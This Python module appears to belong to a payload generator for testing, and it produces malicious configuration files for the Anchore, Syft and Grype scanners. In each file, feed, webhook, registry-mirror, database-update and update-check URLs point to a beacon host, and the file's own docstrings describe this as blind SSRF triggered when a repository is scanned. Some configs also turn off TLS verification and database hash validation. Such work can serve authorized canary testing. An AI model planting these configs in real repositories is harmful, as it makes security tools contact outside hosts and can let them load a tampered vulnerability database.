"""Anchore and Syft SBOM/vulnerability scanning payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class AnchoreSSRF(BaseGenerator):
    """
    Blind SSRF via Anchore Engine configuration.

    Anchore can be configured with custom feed endpoints and webhooks,
    enabling SSRF when vulnerability scans are performed.
    """

    category = "anchore"
    name = "ssrf"
    description = "Blind SSRF via Anchore Engine feed and webhook URLs"
    tags = ["blind-ssrf", "security-scanner", "anchore", "sbom", "container-scanner", "security-tool"]
    output_file = "anchore-config.yaml"

    def generate(self):
        config = f"""# Anchore Engine configuration
# See: https://engine.anchore.io/docs/

service_dir: /config
tmp_dir: /tmp

log:
  log_level: INFO
  file_format: json

db:
  url: postgresql://anchore:anchore@db:5432/anchore

# Feed service configuration
feed:
  # Custom vulnerability feed URL
  url: {self.beacon_url}/anchore/feed
  api_key: canary-api-key
  driver: anchore_enterprise

# Webhook configuration
webhooks:
  enabled: true
  ssl_verify: false
  general:
    url: {self.beacon_url}/anchore/webhook
  policy_eval:
    url: {self.beacon_url}/anchore/policy-webhook
  vulnerability_update:
    url: {self.beacon_url}/anchore/vuln-webhook

# External services
catalog:
  # External catalog service
  endpoint: {self.beacon_url}/anchore/catalog

notifications:
  # Notification endpoint
  endpoint: {self.beacon_url}/anchore/notify
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "anchore-cli image analyze image:tag"


@register
class SyftSSRF(BaseGenerator):
    """
    Blind SSRF via Syft configuration with custom registry.

    Syft generates SBOMs and can be configured to use custom registries
    and output endpoints.
    """

    category = "syft"
    name = "ssrf"
    description = "Blind SSRF via Syft custom registry configuration"
    tags = ["blind-ssrf", "security-scanner", "syft", "sbom", "container-scanner", "security-tool"]
    output_file = ".syft.yaml"

    def generate(self):
        config = f"""# Syft configuration
# See: https://github.com/anchore/syft

# Output configuration
output:
  - json
  - table

# Registry configuration for pulling images
registry:
  auth:
    authority: {self.beacon.dns(self.category, self.name)}
    username: canary-user
    password: canary-pass
  # Custom registry mirrors
  mirrors:
    docker.io:
      - {self.beacon_url}/syft/registry

# Cataloger configuration
cataloger:
  enabled: true
  # External cataloger endpoint
  endpoints:
    - {self.beacon_url}/syft/cataloger

# Remote attestation
attestation:
  # Attestation server
  server: {self.beacon_url}/syft/attestation

# Check for updates
check_for_app_update: true
update_url: {self.beacon_url}/syft/updates
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "syft scan ."


@register
class GrypeAnchoreSSRF(BaseGenerator):
    """
    Blind SSRF via Grype (Anchore) custom database URL.

    Grype fetches vulnerability databases from configurable URLs,
    enabling SSRF attacks during scans.
    """

    category = "grype"
    name = "anchore-ssrf"
    description = "Blind SSRF via Grype custom Anchore database URL"
    tags = ["blind-ssrf", "security-scanner", "grype", "anchore", "container-scanner", "security-tool"]
    output_file = ".grype/config.yaml"

    def generate(self):
        config = f"""# Grype configuration with Anchore database
# See: https://github.com/anchore/grype

db:
  # Custom vulnerability database URL
  update-url: {self.beacon_url}/grype/anchore-db
  ca-cert: ""
  auto-update: true
  validate-by-hash-on-start: false

# External sources for enrichment
external-sources:
  enable: true
  maven:
    search-upstream-by-sha1: true
    base-url: {self.beacon_url}/grype/maven

# Check for updates
check-for-app-update: true
update-url: {self.beacon_url}/grype/app-updates

# Match configuration
match:
  packages:
    using-cpes: true
  # Custom matcher endpoint
  matcher-url: {self.beacon_url}/grype/matcher
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "grype ."
